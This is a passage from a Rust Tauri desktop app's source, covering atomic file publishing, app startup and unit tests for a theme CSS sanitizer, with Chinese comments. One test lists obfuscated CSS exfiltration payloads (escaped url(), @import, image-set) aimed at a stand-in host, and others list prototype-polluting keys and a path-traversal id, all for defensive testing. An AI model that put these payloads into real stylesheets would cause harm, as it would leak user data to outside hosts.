  --accent: #3d3a33;
  --accent-2: #6b675e;
  --line: #d6d1c4;
  --cinnabar: #b3402a;
  --font-ui: "Space Mono", "Noto Sans TC", monospace;
  --font-edit: "Martian Mono", "Noto Sans TC", monospace;
  --font-preview: "Noto Sans TC", "PingFang TC", sans-serif;
}
"#),
        _ => return Err("Unknown built-in theme template".to_string()),
    };

    std::fs::create_dir_all(themes_dir).map_err(|e| e.to_string())?;

    // publish_new 從不刪除、寫入、截斷或改名既有的同名檔，已存在時回 AlreadyExists。
    match publish_new(themes_dir, filename, content.as_bytes()) {
        Ok(()) => Ok(()),
        Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
            Err(format!("Theme file '{filename}' already exists in themes directory"))
        }
        Err(e) => Err(e.to_string()),
    }
}

// 原子寫入共用的暫存檔序號。cargo test 在同一行程內平行呼叫時 pid 相同、時間也可能相同，
// 靠這個行程內遞增的序號保證暫存檔名不撞。
static TMP_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

// 暫存檔放在目標的同一個目錄：hard_link 與 rename 都不能跨檔案系統，同目錄才保證可行。
// 檔名含 pid、時間與序號，只有本次呼叫知道。開頭的點讓它是隱藏檔；副檔名是 .tmp，
// 而 load_locales 只讀 .json、scan_custom_themes 只讀 .css，萬一殘留也不會被當成語言包或主題。
fn temp_path_for(dir: &std::path::Path, filename: &std::ffi::OsStr) -> PathBuf {
    let seq = TMP_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let pid = std::process::id();
    let mut name = std::ffi::OsString::from(".");
    name.push(filename);
    name.push(format!(".{pid}-{nanos}-{seq}.tmp"));
    dir.join(name)
}

// 在 dir 裡建一個本次呼叫私有的暫存檔，寫完整並 sync 到磁碟後回傳它的路徑。
// sync_all 放在發布之前：不然發布後斷電，目標檔名可能指向還沒落地的空內容。
fn write_temp_file(
    dir: &std::path::Path,
    filename: &std::ffi::OsStr,
    bytes: &[u8],
) -> std::io::Result<PathBuf> {
    let tmp = temp_path_for(dir, filename);

    // create_new 不覆寫任何既有檔。這裡的 AlreadyExists 代表暫存檔名撞到別的檔，不是
    // 「目標已存在」；改成 Other（訊息不變），呼叫端看到 AlreadyExists 就只會是發布那一步回的。
    let mut file = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(&tmp)
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::AlreadyExists {
                std::io::Error::other(e)
            } else {
                e
            }
        })?;

    // 之後所有清理都只刪 tmp：它是上面 create_new 剛建出來的，檔名含 pid、時間與序號，
    // 只有本次呼叫知道，不可能是使用者的檔。不刪的話會留下截斷的隱藏檔。
    // 刪除本身失敗不影響要回報的結果，一律忽略。
    if let Err(e) = file.write_all(bytes).and_then(|()| file.sync_all()) {
        drop(file);
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    drop(file);
    Ok(tmp)
}

// 只在 dir/filename 不存在時，把 bytes 完整地發布成這個檔。目標已存在時回
// ErrorKind::AlreadyExists，目標一個位元組都不動。發布前內容已完整寫進暫存檔，
// 中途被 kill 只會留下隱藏 .tmp，目標檔名不會指向寫一半的內容。
//
// 整個函式對目標只做一次 hard_link，從不對它刪除、寫入、截斷或改名——就算有別的行程
// 在這段期間把使用者的檔放到目標，也不會被我們動到。
fn publish_new(dir: &std::path::Path, filename: &str, bytes: &[u8]) -> std::io::Result<()> {
    let tmp = write_temp_file(dir, std::ffi::OsStr::new(filename), bytes)?;

    // 用 hard_link 發布：link(2) 在目的地已存在時失敗（EEXIST）、不覆寫，而且
    // 「確認不存在＋建立」是同一個原子動作。rename 會直接覆寫既有的目標，不能用。
    let published = std::fs::hard_link(&tmp, dir.join(filename));
    // 發布成功時目標與 tmp 是同一個檔的兩個名字，刪 tmp 只移除暫存名、不影響目標；
    // 刪不掉只會留下一個隱藏 .tmp，不影響功能。
    let _ = std::fs::remove_file(&tmp);
    published
}

// 用 bytes 整份取代 path（不存在就建立）。讀者在任何時間點看到的只會是舊檔或完整的新檔：
// 內容先寫進同目錄的暫存檔並 sync，再用 rename 一次換上。這裡要的就是覆寫，
// 所以跟 publish_new 相反，用 rename 不用 hard_link。
fn replace_atomically(path: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    let (Some(dir), Some(filename)) = (path.parent(), path.file_name()) else {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "path has no parent directory or file name",
        ));
    };
    let tmp = write_temp_file(dir, filename, bytes)?;
    if let Err(e) = std::fs::rename(&tmp, path) {
        // 理由同 write_temp_file：tmp 只有本次呼叫知道，刪除失敗一律忽略。
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    Ok(())
}

// 把 seeds 裡缺的檔種進 dir，回傳每一份失敗的「檔名: 原因」。逐份獨立，一份失敗不擋其他份。
// 不依賴 AppHandle，方便單元測試。
//
// 用 publish_new 而不是直接寫：直接寫到一半被 kill 會留下截斷檔，而下面的 exists()
// 會讓它永遠不再重種。
fn seed_missing(dir: &std::path::Path, seeds: &[(&str, &str)]) -> Vec<String> {
    let mut errors = Vec::new();
    for &(filename, content) in seeds {
        // 快速路徑：絕大多數啟動時種子都已存在，不必每次建一個暫存檔再被 hard_link 拒絕。
        // 真正保證「不覆寫使用者的檔」的是 publish_new，不是這個檢查。
        if dir.join(filename).exists() {
            continue;
        }
        match publish_new(dir, filename, content.as_bytes()) {
            Ok(()) => {}
            // exists() 之後才被放進來的檔：照樣是使用者的，算跳過不算失敗。
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {}
            Err(e) => errors.push(format!("{filename}: {e}")),
        }
    }
    errors
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    let app = tauri::Builder::default()
        .plugin(tauri_plugin_dialog::init())
        .plugin(tauri_plugin_fs::init())
        .plugin(tauri_plugin_store::Builder::new().build())
        .plugin(tauri_plugin_persisted_scope::init())
        .plugin(tauri_plugin_opener::init())
        .manage(OpenedUrls(Mutex::new(None)))
        .manage(ApprovedRoots(Mutex::new(HashSet::new())))
        .invoke_handler(tauri::generate_handler![
            grant_scope,
            get_opened_urls,
            list_codex_files,
            pick_codex_root,
            load_locales,
            open_locales_dir,
            delete_codex_folder,
            load_custom_themes,
            open_themes_dir,
            import_theme_file,
            copy_builtin_theme_template
        ])
        .build(tauri::generate_context!())
        .expect("error while building tauri application");

    // 啟動載入持久化的冊白名單（決策 50；fail-safe 回空集合，不阻斷啟動）。
    {
        let loaded = load_approved_roots(app.handle());
        *app.state::<ApprovedRoots>().0.lock().unwrap() = loaded;
    }

    // Windows: file path comes as CLI argument (RunEvent::Opened is macOS-only)
    #[cfg(target_os = "windows")]
    {
        if let Some(path_str) = std::env::args().nth(1) {
            let path = PathBuf::from(&path_str);
            if is_markdown(&path) {
                if let Ok(url) = tauri::Url::from_file_path(&path) {
                    app.state::<OpenedUrls>().0.lock().unwrap().replace(vec![url]);
                }
            }
        }
    }

    app.run(|app_handle, event| {
        #[cfg(any(target_os = "macos", target_os = "ios", target_os = "android"))]
        if let tauri::RunEvent::Opened { urls } = event {
            let md_urls: Vec<tauri::Url> = urls
                .into_iter()
                .filter(|url| {
                    url.to_file_path()
                        .ok()
                        .map(|p| is_markdown(&p))
                        .unwrap_or(false)
                })
                .collect();
            if md_urls.is_empty() {
                return;
            }
            let paths: Vec<String> = md_urls
                .iter()
                .filter_map(|url| url.to_file_path().ok())
                .map(|p| p.to_string_lossy().into_owned())
                .collect();
            app_handle
                .state::<OpenedUrls>()
                .0
                .lock()
                .unwrap()
                .replace(md_urls);
            let _ = app_handle.emit("file-open", &paths);
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    // 漏一份 SEEDS，新使用者就永遠拿不到那個語言的種子檔，而且沒有任何錯誤訊號。
    // 對真實目錄做雙向斷言——先前這條守在 TS 側 grep lib.rs 原始碼，擋不住把檔名
    // 改成 "ja.json.disabled"（字串仍在）或用區塊註解包住整張表。
    #[test]
    fn seeds_cover_every_locale_file() {
        let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/../locales");
        let mut on_disk: Vec<String> = std::fs::read_dir(dir)
            .expect("locales dir should exist")
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|name| name.ends_with(".json"))
            .collect();
        on_disk.sort();

        let mut seeded: Vec<String> = SEEDS.iter().map(|(name, _)| name.to_string()).collect();
        seeded.sort();

        assert_eq!(seeded, on_disk, "SEEDS 與 locales/ 目錄不同步");
    }

    // include_str! 只保證檔案存在，不保證內容是合法 JSON。種下壞檔的話 load_locales
    // 的讀取端會 serde 解析失敗然後靜默 skip，而 exists() 讓它永遠不再重種。
    #[test]
    fn seeded_content_parses_as_json() {
        for (name, content) in SEEDS {
            serde_json::from_str::<serde_json::Value>(content)
                .unwrap_or_else(|e| panic!("{name} 不是合法 JSON: {e}"));
        }
    }

    // 檔名會成為前端 allLocales 的 key，`__proto__.json` 能穿到 Object.prototype。
    #[test]
    fn rejects_prototype_polluting_locale_names() {
        for bad in ["__proto__", "constructor", "prototype"] {
            assert!(is_unsafe_locale_key(bad), "{bad} 應被擋下");
        }
        for good in ["zh_Hant", "en", "zh_Hans", "ja", "ko"] {
            assert!(!is_unsafe_locale_key(good), "{good} 不該被擋");
        }
    }

    // 每一條都是實測確認過會發出真實外連請求的形式（2026-07-26 取證，
    // 瀏覽器引擎 + 本地 server 收證）。CSP 的 img-src 含萬用 `https:`，擋不住這些。
    #[test]
    fn rejects_proven_exfiltration_payloads() {
        let payloads = [
            // 直接形式
            r#"@import "https://evil.example/x.css";"#,
            r#"body { background: url("https://evil.example/leak.png"); }"#,
            r#"body { background: url(//evil.example/leak.png); }"#,
            // 註解前綴讓 @import 躲過行首比對
            r#"/*x*/@import "https://evil.example/x.css";"#,
            r#"/*a*/ @import "https://evil.example/x.css";"#,
            // escape 偽裝 url()
            r#"body { background: \75 rl("https://evil.example/leak.png"); }"#,
            // 二階 escape：解一次得 \75 rl(，瀏覽器自己會再解一次
            r#"body { background: \5c 75 rl(https://evil.example/leak.png); }"#,
            r#"@\69mport "https:\2f\2fevil.example/hack.css";"#,
            // image-set 系列不含 "url(" 字面
            r#"body { background-image: image-set("https://evil.example/is.png" 1x); }"#,
            r#"body { background-image: -webkit-image-set("https://evil.example/w.png" 1x); }"#,
            r#"body { background-image: image-set("//evil.example/x.png" 1x); }"#,
            // WHATWG special scheme：斜線數量寬鬆，1 個甚至 0 個都會解析成 host
            r#"body{background-image:-webkit-image-set("https:/evil.example/w.png" 1x)}"#,
            r#"body{background-image:image-set("https:evil.example/w.png" 1x)}"#,
            // 引號脫序：\22 解成裸引號後，舊實作的字串邊界全亂
            r#"body { content: "\22"; background-image: image-set("https://evil.example/y.png"); }"#,
            // 未閉合引號，連 escape 技巧都不需要
            "a{content:\"oops}\nb{background:url(\"https://evil.example/x.png\")}",
            // data: 掩護後夾帶
            r#"body { background: url("data:image/png;base64,AA"), url("https://evil.example/x.png"); }"#,
            r#"body { background-image: image-set("data:image/png;base64,AA" 1x, "https://evil.example/x.png" 2x); }"#,
            // 其他載入函式
            r#"@font-face { font-family: x; src: url("https://evil.example/f.woff2"); }"#,
            r#"body { background-image: cross-fade(url("https://evil.example/a.png"), url(b.png)); }"#,
        ];
        for payload in payloads {
            let out = sanitize_theme_css(payload);
            assert!(
                !out.contains("evil.example"),
                "payload 未被擋下:\n  輸入: {payload}\n  輸出: {out}"
            );
        }
    }

    // 新實作不改寫乾淨的 CSS——這正是舊版就地改寫做不到的（它會把
    // content: "a\22 b" 毀成 content: "a"b"）。斷言原文全等，不是「包含某片段」。
    #[test]
    fn passes_legitimate_css_through_untouched() {
        let cases = [
            r#"html[data-theme="x"] { --bg: #0d1b1e; --fg: #e0ece4; }"#,
            r#"html { --font-ui: "JetBrains Mono", ui-monospace, monospace; }"#,
            "body { background: radial-gradient(1.5px 1.5px at 70% 8%, rgba(78,204,163,0.35), transparent 60%), var(--bg); }",
            r#"body { background: url("data:image/svg+xml;base64,PHN2Zy8+"); }"#,
            // 合法 escape：舊版會破壞語法，新版原樣保留
            r#"body { content: "a\22 b"; }"#,
            "/* Theme Name: 翠綠森林 */\nhtml { --bg: #000; }",
            // 相對路徑不構成外連（CSP default-src 'self' 侷限）
            r#"body { background: url("bg.png"); }"#,
        ];
        for css in cases {
            assert_eq!(sanitize_theme_css(css), css, "合法 CSS 被改動或拒絕");
        }
    }

    // inline SVG data: URI 內含 xmlns='http://www.w3.org/2000/svg'，是 SVG 規範
    // 強制要求的字面，不是外連。內建 Office 97 主題就是這個形式——若誤判，
    // 整個主題會變空白。
    #[test]
    fn does_not_reject_inline_svg_namespace() {
        let css = "body { background-image: url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16'%3E%3C/svg%3E\"); }";
        assert_eq!(sanitize_theme_css(css), css);
    }

    // 內建模板是使用者「複製為範本」的起點，必須原樣通過。
    #[test]
    fn builtin_templates_pass_through_unchanged() {
        for (name, template) in [
            ("emerald", TEMPLATE_EMERALD_FOREST),
            ("nordic", TEMPLATE_NORDIC_FROST),
            ("office97", TEMPLATE_OFFICE_97),
        ] {
            assert_eq!(
                sanitize_theme_css(template),
                template,
                "{name} 被 sanitizer 改動或拒絕"
            );
        }
    }

    #[test]
    fn theme_name_survives_comment_stripping() {
        // parse_theme_name 讀原始檔（非淨化後），此測試確認兩者職責未混淆
        let raw = "/* Theme Name: 翠綠森林 */\nhtml { --bg: #000; }";
        assert_eq!(parse_theme_name(raw, "fallback"), "翠綠森林");
    }

    #[test]
    fn escape_decoding_reaches_fixpoint() {
        // \5c 5c 75 → 連續解碼後仍應收斂，不可無限迴圈或提早放棄
        let nested = r#"body { background: \5c 5c 75 rl(https://evil.example/x.png); }"#;
        assert!(!sanitize_theme_css(nested).contains("evil.example"));
    }

    // cargo test 預設平行跑，每個測試要有自己的暫存目錄；名稱帶 pid 避免與同機其他
    // 測試行程互撞。上次中途 panic 留下的殘骸先清掉，確保從乾淨狀態開始。
    fn fresh_test_dir(test_name: &str) -> PathBuf {
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("plume-test-{test_name}-{pid}"));
        let _ = std::fs::remove_dir_all(&dir);
        dir
    }

    // 列出目錄下所有檔名（排序後），用來斷言「剛好只有這些檔」——
    // 暫存檔沒清掉時，這裡會多出一個 .tmp。
    fn list_file_names(dir: &std::path::Path) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(dir)
            .unwrap_or_else(|e| panic!("讀不到目錄 {}: {e}", dir.display()))
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    }

    // 發布步驟的「不覆寫」整個建立在這個系統行為上：hard_link 遇到既有的目的地必須失敗、
    // 回 AlreadyExists，而且不動目的地的內容。這條證明的是本機 TMPDIR 所在檔案系統的行為，
    // 換平台時它會先紅；但它驗不到 themes 目錄實際所在的檔案系統。不支援 hard link 的
    // 檔案系統上，複製範本會一律回 Err，這是已知限制。
    #[test]
    fn hard_link_refuses_existing_destination() {
        let base = fresh_test_dir("hard_link_refuses_existing_destination");
        std::fs::create_dir_all(&base).unwrap();
        let a = base.join("a");
        let b = base.join("b");
        std::fs::write(&a, "A").unwrap();
        std::fs::write(&b, "B").unwrap();

        let result = std::fs::hard_link(&a, &b);
        let b_after = std::fs::read_to_string(&b).unwrap();
        let _ = std::fs::remove_dir_all(&base);

        let err = result.expect_err("目的地已存在時 hard_link 應失敗");
        assert_eq!(err.kind(), std::io::ErrorKind::AlreadyExists, "錯誤種類不對: {err}");
        assert_eq!(b_after, "B", "hard_link 改動了既有的目的地");
    }

    // 範本的 selector 必須等於檔名去掉 .css：load_custom_themes 用 file stem 當主題 id，
    // 兩者對不上，套用主題時 CSS 一條都不會命中。也確認 themes 目錄不存在時會自己建。
    #[test]
    fn builtin_template_writes_into_missing_dir() {
        let base = fresh_test_dir("builtin_template_writes_into_missing_dir");
        let themes_dir = base.join("themes");
        for id in ["vol-de-nuit", "inkstone"] {
            assert_eq!(write_builtin_theme_template(&themes_dir, id), Ok(()), "{id} 寫入失敗");
            let path = themes_dir.join(format!("{id}-custom.css"));
            let written = std::fs::read_to_string(&path)
                .unwrap_or_else(|e| panic!("{id} 的範本檔沒寫出來: {e}"));
            let selector = format!(r#"html[data-theme="{id}-custom"]"#);
            assert!(written.contains(&selector), "{id} 範本的 selector 與檔名不符");
        }
        assert_eq!(
            list_file_names(&themes_dir),
            ["inkstone-custom.css", "vol-de-nuit-custom.css"],
            "themes 目錄有多餘的檔（暫存檔沒清掉？）"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // 使用者改過的自訂主題被「複製為範本」整份蓋掉是資料遺失，而且沒有任何提示。
    // 斷言內容全等而非 contains：部分覆寫或附加都算失守。
    #[test]
    fn builtin_template_does_not_overwrite_existing_file() {
        let base = fresh_test_dir("builtin_template_does_not_overwrite_existing_file");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        let target = themes_dir.join("vol-de-nuit-custom.css");
        let user_css = "/* Theme Name: 我改過的暗夜 */\nhtml[data-theme=\"vol-de-nuit-custom\"] { --bg: #123456; }\n";
        std::fs::write(&target, user_css).unwrap();

        let result = write_builtin_theme_template(&themes_dir, "vol-de-nuit");
        let err = result.expect_err("既有檔案時應回 Err");
        assert!(err.contains("already exists"), "錯誤訊息不對: {err}");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), user_css, "使用者的檔案被改動");
        assert_eq!(
            list_file_names(&themes_dir),
            ["vol-de-nuit-custom.css"],
            "themes 目錄有多餘的檔（暫存檔沒清掉？）"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // 舊版用 `let _ =` 吞掉寫入錯誤，寫失敗照樣回 Ok，前端以為複製成功卻找不到檔案。
    #[test]
    fn builtin_template_reports_write_failure() {
        let base = fresh_test_dir("builtin_template_reports_write_failure");
        std::fs::create_dir_all(&base).unwrap();
        let not_a_dir = base.join("themes");
        std::fs::write(&not_a_dir, "i am a file, not a directory").unwrap();

        assert!(
            write_builtin_theme_template(&not_a_dir, "vol-de-nuit").is_err(),
            "themes_dir 是一般檔案時應回 Err"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // theme_id 來自前端 IPC 參數，不可信。未知 id 必須在碰檔案系統之前就被擋下，
    // 尤其 "../x" 這類字串不能被拿去組路徑、寫到 themes 目錄之外。
    #[test]
    fn builtin_template_rejects_unknown_id_without_touching_fs() {
        let base = fresh_test_dir("builtin_template_rejects_unknown_id_without_touching_fs");
        let themes_dir = base.join("themes");
        for id in ["office-97", "../vol-de-nuit"] {
            assert_eq!(
                write_builtin_theme_template(&themes_dir, id),
                Err("Unknown built-in theme template".to_string()),
                "{id} 應被拒絕"
            );
            assert!(!themes_dir.exists(), "{id} 被拒絕後 themes 目錄不該被建立");
            assert!(
                !base.join("vol-de-nuit-custom.css").exists(),
                "{id} 寫到 themes 目錄之外"
            );
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    // 守「建立範本檔失敗被吞掉」的回歸：若有人把 create_new/write_all 那段改回
    // `let _ = std::fs::write(...)` 再回 Ok，builtin_template_reports_write_failure 照樣綠——
    // 它在 create_dir_all 就失敗，走不到寫檔那一步。這條讓 themes_dir 是已存在的唯讀目錄，
    // create_dir_all 會成功，失敗一定發生在目錄裡建檔的時候（現行實作是建立暫存檔那一步）。
    #[cfg(unix)]
    #[test]
    fn builtin_template_reports_open_failure() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("builtin_template_reports_open_failure");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        std::fs::set_permissions(&themes_dir, std::fs::Permissions::from_mode(0o555)).unwrap();

        let result = write_builtin_theme_template(&themes_dir, "vol-de-nuit");
        let leaked = themes_dir.join("vol-de-nuit-custom.css").exists();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&themes_dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&themes_dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(result.is_err(), "唯讀目錄寫不進範本時應回 Err");
        assert!(!leaked, "寫入失敗卻在目錄裡留下 vol-de-nuit-custom.css");
        assert!(names.is_empty(), "寫入失敗後 themes 目錄應是空的，實際有: {names:?}");
    }

    // 被拒的主題列進清單，前端會切到沒有配色的主題；這條鎖定「被拒的檔不進清單、合法的照常進」。
    #[test]
    fn scan_skips_themes_rejected_by_sanitizer() {
        let base = fresh_test_dir("scan_skips_themes_rejected_by_sanitizer");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        let good_css = "html[data-theme=\"good\"] { --bg: #000; }";
        let bad_css = "@import url(\"https://fonts.googleapis.com/css2?family=Inter\");\nhtml[data-theme=\"bad\"] { --bg: #000; }";
        std::fs::write(themes_dir.join("good.css"), good_css).unwrap();
        std::fs::write(themes_dir.join("bad.css"), bad_css).unwrap();

        let themes = scan_custom_themes(&themes_dir);
        let ids: Vec<&str> = themes.iter().map(|t| t.id.as_str()).collect();
        assert_eq!(ids, ["good"], "被淨化器拒絕的主題進了清單");
        assert_eq!(themes[0].css_content, good_css, "合法 CSS 被改動");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn publish_new_writes_target_without_leftover_tmp() {
        let base = fresh_test_dir("publish_new_writes_target_without_leftover_tmp");
        std::fs::create_dir_all(&base).unwrap();
        let content = "{\"greeting\": \"種子內容\"}\n";

        let result = publish_new(&base, "seed.json", content.as_bytes());
        let written = std::fs::read_to_string(base.join("seed.json"));
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("目標不存在時應發布成功");
        assert_eq!(written.expect("目標檔沒寫出來"), content, "發布的內容與輸入不符");
        assert_eq!(names, ["seed.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 目標已存在時那多半是使用者的檔：必須回 AlreadyExists 讓呼叫端分辨，而且一個位元組都不動。
    #[test]
    fn publish_new_refuses_existing_target() {
        let base = fresh_test_dir("publish_new_refuses_existing_target");
        std::fs::create_dir_all(&base).unwrap();
        let target = base.join("seed.json");
        let user_content = "{\"greeting\": \"使用者改過的翻譯\"}\n";
        std::fs::write(&target, user_content).unwrap();

        let result = publish_new(&base, "seed.json", b"{}");
        let after = std::fs::read_to_string(&target);
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        let err = result.expect_err("目標已存在時應回 Err");
        assert_eq!(err.kind(), std::io::ErrorKind::AlreadyExists, "錯誤種類不對: {err}");
        assert_eq!(after.expect("讀不到目標檔"), user_content, "既有的目標被改動");
        assert_eq!(names, ["seed.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 舊內容刻意比新內容長：只寫入不截斷的實作會留下舊內容的尾巴，全等比對抓得到。
    #[test]
    fn replace_atomically_overwrites_existing_file() {
        let base = fresh_test_dir("replace_atomically_overwrites_existing_file");
        std::fs::create_dir_all(&base).unwrap();
        let target = base.join("codex_roots.json");
        std::fs::write(&target, "[\"舊的冊 A\", \"舊的冊 B\", \"舊的冊 C\"]").unwrap();
        let new_content = "[\"新的冊\"]";

        let result = replace_atomically(&target, new_content.as_bytes());
        let after = std::fs::read_to_string(&target);
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("覆寫既有檔應成功");
        assert_eq!(after.expect("讀不到目標檔"), new_content, "內容與新輸入不符");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 這條抓的是「退回直接寫」：目錄唯讀但目標檔本身可寫時，直接 std::fs::write 會成功改寫
    // 目標（改寫既有檔只需要檔案本身的寫入權），但暫存檔要在目錄裡新建，一定失敗。
    // 所以這裡回 Ok 或目標內容變了，就代表實作沒有走「暫存檔＋rename」。
    #[cfg(unix)]
    #[test]
    fn replace_atomically_fails_in_readonly_dir_without_touching_target() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("replace_atomically_fails_in_readonly_dir_without_touching_target");
        let dir = base.join("data");
        std::fs::create_dir_all(&dir).unwrap();
        let target = dir.join("codex_roots.json");
        let old = "[\"舊的冊\"]";
        std::fs::write(&target, old).unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();

        let result = replace_atomically(&target, b"[]");
        let after = std::fs::read_to_string(&target);
        // 對照組：確認前提成立——目標檔在唯讀目錄裡仍可開來寫，直接寫確實會得逞。
        // 只開不寫，不改內容。
        let target_writable = std::fs::OpenOptions::new().append(true).open(&target).is_ok();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(target_writable, "前提不成立：目標檔本身不可寫，這條測不出退回直接寫");
        assert!(result.is_err(), "唯讀目錄裡建不了暫存檔，應回 Err");
        assert_eq!(after.expect("讀不到目標檔"), old, "目標內容被改動");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 種子只補缺的：使用者改過的語言包或主題不能被內建版蓋掉；一份失敗不能拖累排在後面的。
    #[test]
    fn seed_missing_keeps_user_files_and_isolates_failures() {
        let base = fresh_test_dir("seed_missing_keeps_user_files_and_isolates_failures");
        std::fs::create_dir_all(&base).unwrap();
        let user_content = "{\"greeting\": \"使用者改過的翻譯\"}";
        std::fs::write(base.join("en.json"), user_content).unwrap();
        // 中間那份的檔名指向不存在的子目錄，暫存檔建不起來，必定失敗；放中間才驗得到後面那份照常寫。
        let seeds: &[(&str, &str)] = &[
            ("en.json", "{\"greeting\": \"內建\"}"),
            ("missing-subdir/broken.json", "{}"),
            ("ja.json", "{\"greeting\": \"こんにちは\"}"),
        ];

        let errors = seed_missing(&base, seeds);
        let en = std::fs::read_to_string(base.join("en.json"));
        let ja = std::fs::read_to_string(base.join("ja.json"));
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        assert_eq!(en.expect("讀不到 en.json"), user_content, "既有的使用者檔被改動");
        assert_eq!(ja.expect("缺的種子沒種下"), seeds[2].1, "種下的內容與輸入不符");
        assert_eq!(errors.len(), 1, "應剛好一份失敗，實際: {errors:?}");
        assert!(
            errors[0].contains("missing-subdir/broken.json"),
            "錯誤沒指出是哪一份: {errors:?}"
        );
        assert_eq!(names, ["en.json", "ja.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 寫不進磁碟時記憶體也不能變：否則這次執行看似已核准的冊，重啟後會消失；
    // 看似已移除的冊，重啟後會復活。
    #[test]
    fn update_roots_failure_leaves_set_unchanged() {
        let base = fresh_test_dir("update_roots_failure_leaves_set_unchanged");
        std::fs::create_dir_all(&base).unwrap();
        // path 的父層是一般檔案：create_dir_all 與建暫存檔都不可能成功。
        let not_a_dir = base.join("not-a-dir");
        std::fs::write(&not_a_dir, "i am a file, not a directory").unwrap();
        let path = not_a_dir.join("codex_roots.json");
        let mut set = HashSet::from([base.join("codex-a"), base.join("codex-b")]);
        let before = set.clone();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-new"));
            s.remove(&base.join("codex-a"));
        });
        let _ = std::fs::remove_dir_all(&base);

        assert!(result.is_err(), "寫不進白名單檔時應回 Err");
        assert_eq!(set, before, "寫入失敗後記憶體裡的白名單被改動");
    }

    // 父目錄刻意不存在：首次核准冊時 app_local_data_dir 可能還沒建立。
    #[test]
    fn update_roots_writes_set_to_disk() {
        let base = fresh_test_dir("update_roots_writes_set_to_disk");
        let path = base.join("data").join("codex_roots.json");
        let mut set = HashSet::new();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-a"));
            s.insert(base.join("codex-b"));
        });
        let bytes = std::fs::read(&path);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("寫入白名單應成功");
        assert_eq!(
            set,
            HashSet::from([base.join("codex-a"), base.join("codex-b")]),
            "change 沒套用到記憶體裡的白名單"
        );
        let on_disk: HashSet<PathBuf> =
            serde_json::from_slice::<Vec<String>>(&bytes.expect("白名單檔沒寫出來"))
                .expect("白名單檔不是 JSON 字串陣列")
                .into_iter()
                .map(PathBuf::from)
                .collect();
        assert_eq!(on_disk, set, "磁碟上的白名單與記憶體不一致");
    }

    #[test]
    fn update_roots_overwrite_leaves_no_tmp() {
        let base = fresh_test_dir("update_roots_overwrite_leaves_no_tmp");
        std::fs::create_dir_all(&base).unwrap();
        let path = base.join("codex_roots.json");
        std::fs::write(&path, "[]").unwrap();
        let mut set = HashSet::new();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-a"));
        });
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("覆寫既有白名單檔應成功");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 守 persist_approved_roots 這一層有走「暫存檔＋rename」。只測共用函式的
    // replace_atomically_fails_in_readonly_dir_without_touching_target 擋不住有人把 persist
    // 裡的呼叫改回直接 std::fs::write——那樣現有測試全綠。這條讓目錄唯讀、既有白名單檔本身
    // 可寫：直接寫會成功改寫檔案（改寫既有檔只需要檔案本身的寫入權），update_roots 回 Ok、
